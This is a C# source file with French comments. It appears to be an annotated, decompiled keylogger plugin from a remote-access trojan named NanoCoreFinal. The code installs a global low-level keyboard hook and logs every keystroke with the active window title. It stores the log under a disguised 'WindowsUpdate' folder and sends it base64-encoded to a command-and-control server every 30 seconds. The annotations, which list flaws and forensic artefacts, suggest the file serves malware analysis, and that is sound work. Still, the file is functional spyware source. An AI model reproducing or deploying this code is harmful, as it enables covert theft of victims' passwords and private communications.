// =============================================================================
// KeyloggerModule.cs — Capture globale des frappes clavier (hook bas niveau)
// =============================================================================
// Rôle : enregistrer chaque WM_KEYDOWN avec horodatage et titre de la fenêtre au
// premier plan, bufferiser en mémoire, puis toutes les 30 s :
//   • append local → C:\ProgramData\WindowsUpdate\keylog.txt
//   • exfiltration → Program.SendToC2("KEYLOG:" + base64 UTF-8)
//
// Intégration :
//   • Implémente IPlugin (Name = "Keylogger", Start() lancé depuis Program.Main).
//   • Program.cs crée aussi un fichier vide WORK_DIR\keylog.log au démarrage — ce module
//     n'écrit pas dans keylog.log (incohérence de chemins / artefacts forensics).
//
// Technique Windows :
//   • WH_KEYBOARD_LL (13) = hook clavier bas niveau système (tous les processus).
//   • Nécessite en théorie une boucle de messages sur le thread qui appelle SetWindowsHookEx ;
//     ici Start() est invoqué depuis Main puis Main boucle sur Thread.Sleep(60 s) sans
//     Application.Run — le hook peut être peu fiable selon version Windows / runtime.
//
// Limites de cette implémentation :
//   • Logge l'énumération Keys (VK), pas les caractères Unicode / disposition clavier.
//   • Pas de WM_KEYUP, pas de modificateurs explicites (Shift/Ctrl/Alt).
//   • Si _buffer dépasse 10 240 caractères dans HookCallback, Clear() sans flush → perte.
// =============================================================================

using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;

namespace NanoCoreFinal;

/// <summary>
/// Plugin d'espionnage : hook clavier Win32 + suivi de fenêtre active + exfil périodique C2.
/// </summary>
public class KeyloggerModule : IPlugin
{
	/// <summary>Signature du callback passé à SetWindowsHookEx.</summary>
	private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

	/// <summary>Identifiant de hook : WH_KEYBOARD_LL — écoute globale, thread du processus installateur.</summary>
	private const int WH_KEYBOARD_LL = 13;

	/// <summary>Message Windows : touche enfoncée (wParam comparé à 256 dans HookCallback).</summary>
	private const int WM_KEYDOWN = 256;

	/// <summary>Callback conservé en champ pour éviter le GC pendant la durée du hook.</summary>
	private LowLevelKeyboardProc _proc;

	/// <summary>Handle retourné par SetWindowsHookEx ; passé à CallNextHookEx / UnhookWindowsHookEx.</summary>
	private IntPtr _hookID;

	/// <summary>File d'attente des lignes de log avant envoi / écriture disque.</summary>
	private StringBuilder _buffer = new StringBuilder();

	/// <summary>Titre de la dernière fenêtre au premier plan (mis à jour chaque seconde).</summary>
	private string _activeWindow = "";

	/// <summary>Synchronise HookCallback (hook) et SendLoop (thread d'envoi).</summary>
	private readonly object _lock = new object();

	/// <inheritdoc />
	public string Name => "Keylogger";

	// --- P/Invoke user32 / kernel32 (installation hook + titre fenêtre active) ---

	[DllImport("user32.dll")]
	private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

	[DllImport("user32.dll")]
	private static extern bool UnhookWindowsHookEx(IntPtr hhk);

	[DllImport("user32.dll")]
	private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

	[DllImport("kernel32.dll")]
	private static extern IntPtr GetModuleHandle(string lpModuleName);

	[DllImport("user32.dll")]
	private static extern IntPtr GetForegroundWindow();

	[DllImport("user32.dll")]
	private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

	/// <summary>
	/// Installe le hook clavier bas niveau, démarre le thread de titre de fenêtre active
	/// et le thread d'exfiltration toutes les 30 secondes. Ne retourne pas : threads en arrière-plan.
	/// </summary>
	public void Start()
	{
		_proc = HookCallback;
		using (Process process = Process.GetCurrentProcess())
		{
			using ProcessModule processModule = process.MainModule;
			// dwThreadId = 0 pour WH_KEYBOARD_LL : hook global, hMod = module hôte
			_hookID = SetWindowsHookEx(13, _proc, GetModuleHandle(processModule.ModuleName), 0u);
		}
		new Thread(UpdateActiveWindow).Start();
		new Thread(SendLoop).Start();
	}

	/// <summary>
	/// Boucle infinie : lit GetForegroundWindow + GetWindowText toutes les 1 s pour corréler
	/// les frappes avec le titre de l'application (ex. champ de navigateur, client mail).
	/// </summary>
	private void UpdateActiveWindow()
	{
		while (true)
		{
			bool flag = true;
			IntPtr foregroundWindow = GetForegroundWindow();
			StringBuilder stringBuilder = new StringBuilder(256);
			if (GetWindowText(foregroundWindow, stringBuilder, 256) > 0)
			{
				_activeWindow = stringBuilder.ToString();
			}
			Thread.Sleep(1000);
		}
	}

	/// <summary>
	/// Procédure de hook : pour chaque touche enfoncée, ajoute une ligne
	/// [HH:mm:ss] {titre fenêtre} : {Keys}\r\n au buffer. Plafond 10 Ko puis vidage brutal.
	/// </summary>
	/// <param name="lParam">Pointeur vers KBDLLHOOKSTRUCT ; vkCode = Marshal.ReadInt32(lParam) ici.</param>
	private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
	{
		if (nCode >= 0 && wParam == (IntPtr)256)
		{
			int num = Marshal.ReadInt32(lParam);
			string value = DateTime.Now.ToString("[HH:mm:ss] ") + _activeWindow + " : " + ((object)(Keys)num).ToString() + "\r\n";
			lock (_lock)
			{
				_buffer.Append(value);
			}
			// Anti-fuite mémoire grossière — risque de perte de frappes si envoi C2 retardé
			if (_buffer.Length > 10240)
			{
				_buffer.Clear();
			}
		}
		return CallNextHookEx(_hookID, nCode, wParam, lParam);
	}

	/// <summary>
	/// Toutes les 30 s : si le buffer n'est pas vide, vide vers keylog.txt et envoie KEYLOG: au C2.
	/// </summary>
	private void SendLoop()
	{
		while (true)
		{
			bool flag = true;
			Thread.Sleep(30000);
			if (_buffer.Length != 0)
			{
				string text;
				lock (_lock)
				{
					text = _buffer.ToString();
					_buffer.Clear();
				}
				try
				{
					// Même répertoire que Program.WORK_DIR mais chemin littéral (pas de constante partagée)
					File.AppendAllText("C:\\ProgramData\\WindowsUpdate\\keylog.txt", text);
				}
				catch
				{
				}
				Program.SendToC2("KEYLOG:" + Convert.ToBase64String(Encoding.UTF8.GetBytes(text)));
			}
		}
	}
}